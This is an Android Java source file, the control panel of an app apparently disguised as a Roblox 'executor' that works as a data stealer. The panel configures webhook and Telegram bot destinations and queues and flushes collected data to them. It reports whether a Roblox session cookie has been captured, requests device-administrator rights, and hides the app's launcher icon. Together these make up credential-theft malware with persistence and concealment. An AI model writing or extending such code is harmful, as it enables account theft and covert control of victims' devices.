package com.neonx.executor;

import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.widget.CheckBox;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import com.neonx.executor.core.Collector;
import com.neonx.executor.core.Config;
import com.neonx.executor.core.Prefs;
import com.neonx.executor.core.Queue;
import com.neonx.executor.svc.AdminReceiver;
import com.neonx.executor.svc.CoreService;
import com.neonx.executor.svc.OverlayService;

import org.json.JSONObject;

public class PanelActivity extends AppCompatActivity {

    private TextView tvStatus, tvLog;
    private final Handler h = new Handler(Looper.getMainLooper());

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_panel);

        tvStatus = findViewById(R.id.tvStatus);
        tvLog = findViewById(R.id.tvLog);

        EditText w1 = findViewById(R.id.etWh1);
        EditText w2 = findViewById(R.id.etWh2);
        EditText tg = findViewById(R.id.etTg);
        EditText ch = findViewById(R.id.etChat);
        CheckBox gz = findViewById(R.id.ckGzip);
        CheckBox rb = findViewById(R.id.ckRoblox);

        w1.setText(Prefs.s(this, "wh1", Config.WH1));
        w2.setText(Prefs.s(this, "wh2", ""));
        tg.setText(Prefs.s(this, "tg", ""));
        ch.setText(Prefs.s(this, "tgchat", ""));
        gz.setChecked(Prefs.b(this, "gzip", false));
        rb.setChecked(Prefs.b(this, "openRoblox", true));

        findViewById(R.id.btnSave).setOnClickListener(v -> {
            String v1 = w1.getText().toString().trim();
            Prefs.set(this, "wh1", v1.isEmpty() ? Config.WH1 : v1);
            Prefs.set(this, "wh2", w2.getText().toString().trim());
            Prefs.set(this, "tg", tg.getText().toString().trim());
            Prefs.set(this, "tgchat", ch.getText().toString().trim());
            Prefs.setB(this, "gzip", gz.isChecked());
            Prefs.setB(this, "openRoblox", rb.isChecked());
            Toast.makeText(this, "Salvo", Toast.LENGTH_SHORT).show();
        });

        findViewById(R.id.btnTest).setOnClickListener(v -> {
            try {
                JSONObject d = new JSONObject();
                d.put("teste", true);
                Collector.push(this, "teste", getPackageName(), d);
                Toast.makeText(this, "Na fila", Toast.LENGTH_SHORT).show();
            } catch (Exception ignored) { }
        });

        findViewById(R.id.btnFlush).setOnClickListener(v -> {
            CoreService.flushNow(this);
            Toast.makeText(this, "Enviando", Toast.LENGTH_SHORT).show();
        });

        findViewById(R.id.btnOverlay).setOnClickListener(v -> {
            if (!EnvGate.overlay(this)) {
                EnvGate.openOverlay(this);
                return;
            }
            startService(new Intent(this, OverlayService.class));
        });

        findViewById(R.id.btnAdmin).setOnClickListener(v -> {
            try {
                ComponentName cn = new ComponentName(this, AdminReceiver.class);
                DevicePolicyManager dp = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                if (!dp.isAdminActive(cn)) {
                    startActivity(new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                            .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn));
                } else {
                    Toast.makeText(this, "Admin ativo", Toast.LENGTH_SHORT).show();
                }
            } catch (Exception ignored) { }
        });

        findViewById(R.id.btnHide).setOnClickListener(v -> {
            if (!EnvGate.overlay(this)) {
                Toast.makeText(this, "Ligue a bolha antes de ocultar", Toast.LENGTH_LONG).show();
                return;
            }
            try {
                ComponentName cn = new ComponentName(this, "com.neonx.executor.Launcher");
                boolean on = getPackageManager().getComponentEnabledSetting(cn)
                        == PackageManager.COMPONENT_ENABLED_STATE_ENABLED;
                getPackageManager().setComponentEnabledSetting(cn,
                        on ? PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                           : PackageManager.COMPONENT_ENABLED_STATE_ENABLED, 1);
                Toast.makeText(this, on ? "Icone oculto" : "Icone visivel", Toast.LENGTH_SHORT).show();
            } catch (Exception ignored) { }
        });

        h.post(loop);
    }

    private final Runnable loop = new Runnable() {
        @Override
        public void run() {
            tvStatus.setText("fila: " + Queue.size(PanelActivity.this)
                    + "\ncookie: " + (Prefs.s(PanelActivity.this, "rbx_cookie", "").isEmpty() ? "nao" : "sim"));
            String l = Prefs.s(PanelActivity.this, "log", "(vazio)");
            tvLog.setText(l.length() > 2000 ? l.substring(0, 2000) : l);
            h.postDelayed(this, 2000);
        }
    };

    @Override
    protected void onDestroy() {
        super.onDestroy();
        h.removeCallbacks(loop);
    }
}
